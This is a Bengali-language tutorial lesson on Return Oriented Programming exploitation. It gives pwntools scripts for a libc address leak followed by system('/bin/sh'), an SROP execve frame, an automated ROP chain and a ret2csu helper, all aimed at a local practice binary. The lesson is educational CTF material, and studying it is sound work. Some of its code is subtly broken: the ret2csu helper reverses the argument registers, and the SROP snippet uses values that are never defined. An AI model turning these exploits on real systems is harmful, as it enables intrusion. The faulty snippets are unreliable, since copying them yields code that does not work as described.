# ক্লাস ০২: Return Oriented Programming (ROP) Chains 🔗

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** Assembly, Buffer Overflow (Class 01), x86/x64

---

## 🎯 এই ক্লাসে যা শিখবেন

- ROP কী এবং কেন প্রয়োজন
- Gadget খোঁজা ও chain তৈরি
- ret2libc vs ROP পার্থক্য
- 64-bit ROP: calling convention
- SROP (Sigreturn Oriented Programming)
- Automated ROP chain generation

---

## ১. ROP কেন দরকার?

```
সমস্যা:
- DEP/NX চালু → Stack/Heap এ shellcode execute হয় না
- ASLR চালু → libc address random

সমাধান: ROP (Return Oriented Programming)
- Shellcode লেখার বদলে, ইতিমধ্যে মেমোরিতে থাকা code এর
  ছোট ছোট টুকরো (gadgets) chain করি
- প্রতিটি gadget শেষ হয় RET instruction দিয়ে
- Stack এ address সাজিয়ে আমরা control flow নিই
```

---

## ২. ROP Gadget কী?

```asm
; Gadget = ছোট instruction sequence যা RET দিয়ে শেষ
; উদাহরণ gadgets:

; Gadget 1: "pop rdi ; ret"
pop rdi
ret

; Gadget 2: "pop rsi ; pop r15 ; ret"
pop rsi
pop r15
ret

; Gadget 3: "mov [rdi], rsi ; ret"
mov [rdi], rsi
ret

; এগুলো binary তে ইতিমধ্যে আছে!
; আমাদের শুধু ADDRESS জানলেই হবে।
```

---

## ৩. ROPgadget ও ropper দিয়ে Gadget খোঁজা

```bash
# ROPgadget ইনস্টল
pip3 install ROPgadget

# সব gadget দেখুন
ROPgadget --binary ./vuln64

# নির্দিষ্ট gadget খুঁজুন
ROPgadget --binary ./vuln64 --re "pop rdi"
ROPgadget --binary ./vuln64 --re "pop rdi.*ret"

# libc তে gadget খুঁজুন
ROPgadget --binary /lib/x86_64-linux-gnu/libc.so.6 --re "pop rdi ; ret"

# ropper (আরেকটি ভালো টুল)
pip3 install ropper
ropper --file ./vuln64 --search "pop rdi"
ropper --file ./vuln64 --chain "execve" --badbytes 00

# pwntools এর ROP module
python3 -c "
from pwn import *
elf = ELF('./vuln64')
rop = ROP(elf)
print(rop.find_gadget(['pop rdi', 'ret']))
"
```

---

## ৪. 64-bit ROP — ret2libc উদাহরণ

### টার্গেট: system("/bin/sh") call করা

```python
#!/usr/bin/env python3
# rop_ret2libc.py
from pwn import *

# Binary ও libc লোড করুন
elf  = ELF("./vuln64")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
rop  = ROP(elf)

# ─── Step 1: Gadget খুঁজুন ───────────────────────────
# "pop rdi ; ret" gadget — rdi = 1st argument in x64
POP_RDI = rop.find_gadget(["pop rdi", "ret"])[0]

# ─── Step 2: libc leak এর জন্য PLT/GOT ব্যবহার ──────
# puts(puts_got) → libc address লিক করুন
PUTS_PLT = elf.plt["puts"]
PUTS_GOT = elf.got["puts"]
MAIN     = elf.symbols["main"]

# ─── Step 3: Leak payload ─────────────────────────────
OFFSET = 88

leak_payload = flat(
    b"A" * OFFSET,
    POP_RDI,         # gadget: pop rdi; ret
    PUTS_GOT,        # rdi = puts@GOT (address to leak)
    PUTS_PLT,        # call puts → prints puts real addr
    MAIN             # main() এ ফিরুন (2nd stage এর জন্য)
)

p = process("./vuln64")
p.send(leak_payload + b"\n")

# ─── Step 4: Leaked address parse ────────────────────
p.recvuntil(b"Input: ")
leaked = u64(p.recvline().strip().ljust(8, b"\x00"))
log.info(f"Leaked puts address: {hex(leaked)}")

# libc base = leaked - symbol offset
libc.address = leaked - libc.symbols["puts"]
log.info(f"libc base: {hex(libc.address)}")

# ─── Step 5: system("/bin/sh") call ──────────────────
SYSTEM = libc.symbols["system"]
BIN_SH = next(libc.search(b"/bin/sh\x00"))

# ret gadget for stack alignment (16-byte)
RET_GADGET = rop.find_gadget(["ret"])[0]

exploit_payload = flat(
    b"A" * OFFSET,
    RET_GADGET,      # 16-byte alignment fix
    POP_RDI,
    BIN_SH,          # rdi = "/bin/sh"
    SYSTEM           # call system()
)

p.send(exploit_payload + b"\n")
p.interactive()
```

---

## ৫. ROP Chain — write() দিয়ে Leak (আরেকটি পদ্ধতি)

```python
#!/usr/bin/env python3
# write() syscall দিয়ে libc leak
from pwn import *

elf = ELF("./vuln64")

# write(1, write_got, 8) call করি
# rdi=1 (stdout), rsi=address, rdx=8 (bytes)

rop = ROP(elf)
rop.call("write", [1, elf.got["write"], 8])
rop.call("main")  # restart করুন

OFFSET = 88
payload = b"A" * OFFSET + rop.chain()

p = process("./vuln64")
p.send(payload + b"\n")
p.recvuntil(b"Input: ")

# Leaked write() address parse
leaked_write = u64(p.read(8))
log.info(f"write() @ {hex(leaked_write)}")

# libc base calculate
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
libc.address = leaked_write - libc.symbols["write"]
log.info(f"libc base @ {hex(libc.address)}")
```

---

## ৬. SIGROP (Sigreturn Oriented Programming)

```
কখন SROP ব্যবহার করবেন:
- মাত্র একটি গুরুত্বপূর্ণ gadget আছে: "syscall ; ret"
- ROP gadget তেমন নেই (stripped binary)
- sigreturn syscall ব্যবহার করে সমস্ত register সেট করা যায়
```

```python
#!/usr/bin/env python3
from pwn import *

# SROP: sigreturn frame দিয়ে সব register control করুন
context.arch = "amd64"
context.os   = "linux"

# Target: execve("/bin/sh", NULL, NULL)
frame = SigreturnFrame()
frame.rax = 59           # execve syscall নম্বর
frame.rdi = BIN_SH_ADDR  # "/bin/sh" এর address
frame.rsi = 0            # argv = NULL
frame.rdx = 0            # envp = NULL
frame.rip = SYSCALL_GADGET  # "syscall ; ret"

SYSCALL_RET = 0x40014a  # binary তে "syscall ; ret"
OFFSET = 72

payload = flat(
    b"A" * OFFSET,
    SYSCALL_RET,
    bytes(frame)
)
```

---

## ৭. Automated ROP — pwntools ROP class

```python
#!/usr/bin/env python3
from pwn import *

# pwntools স্বয়ংক্রিয়ভাবে ROP chain তৈরি করতে পারে!
elf  = ELF("./vuln64")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")

rop_leak = ROP(elf)
rop_leak.puts(elf.got["__libc_start_main"])
rop_leak.main()

# Send leak payload
p = process("./vuln64")
payload = b"A" * 88 + rop_leak.chain()
p.send(payload + b"\n")
p.recvuntil(b">\n")
libc_start = u64(p.recvline()[:8].ljust(8, b"\x00"))
libc.address = libc_start - libc.sym["__libc_start_main"]

# Auto-build exploit ROP
rop_exploit = ROP([elf, libc])
rop_exploit.execve(next(libc.search(b"/bin/sh\x00")), 0, 0)
payload2 = b"A" * 88 + rop_exploit.chain()
p.send(payload2 + b"\n")
p.interactive()
```

---

## ৮. CTF Real Example: ret2csu

```python
#!/usr/bin/env python3
# ret2csu — যখন gadget কম, __libc_csu_init এর gadget ব্যবহার করুন
from pwn import *

# __libc_csu_init এ সাধারণত এই gadgets থাকে:
# Gadget 1 (csu_pop): pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
# Gadget 2 (csu_call): mov rdx, r15; mov rsi, r14; mov edi, r13d; call [r12+rbx*8]

def ret2csu(func_addr, a1, a2, a3):
    """3টি argument সহ function call করুন"""
    CSU_POP  = 0x40122a  # Gadget 1 address
    CSU_CALL = 0x401210  # Gadget 2 address

    chain = b""
    chain += p64(CSU_POP)
    chain += p64(0)      # rbx = 0 (call [r12+0])
    chain += p64(1)      # rbp = 1
    chain += p64(func_addr)   # r12 = func to call
    chain += p64(a3)     # r13 → edi (3rd arg)
    chain += p64(a2)     # r14 → rsi (2nd arg)
    chain += p64(a1)     # r15 → rdx (1st arg)
    chain += p64(CSU_CALL)
    chain += b"\x00" * 56   # padding (CSU_CALL-এর পরের registers)
    return chain
```

---

## ৯. প্র্যাকটিস রিসোর্স

```
ROP চ্যালেঞ্জ:
├── ROPEmporium (ropemporium.com) — সেরা ROP শেখার সাইট!
│   ├── ret2win, split, callme, write4, badchars
│   ├── fluff, pivot, ret2csu
│   └── প্রতিটি challenge একটি নতুন technique
│
├── pwn.college — Program Security → Return Oriented Programming
├── HackTheBox PWN → Space, Ropme, Never Give Up
└── CTFtime.org → CTF competitions এ PWN challenges
```

---

## ✅ চেকলিস্ট

- [ ] ROP এর মূল ধারণা বুঝি
- [ ] ROPgadget দিয়ে gadget খুঁজতে পারি
- [ ] 64-bit ret2libc লিখতে পারি (PIE disabled)
- [ ] ASLR থাকলে libc leak করতে পারি (2-stage exploit)
- [ ] SROP এর ধারণা বুঝি
- [ ] pwntools ROP class ব্যবহার করতে পারি
- [ ] ROPEmporium সব challenge সম্পন্ন করেছি

---

[⬅️ Class 01: Buffer Overflow](class-01.md) | [🏠 হোম](README.md) | [➡️ Class 03: Heap Exploitation](class-03.md)
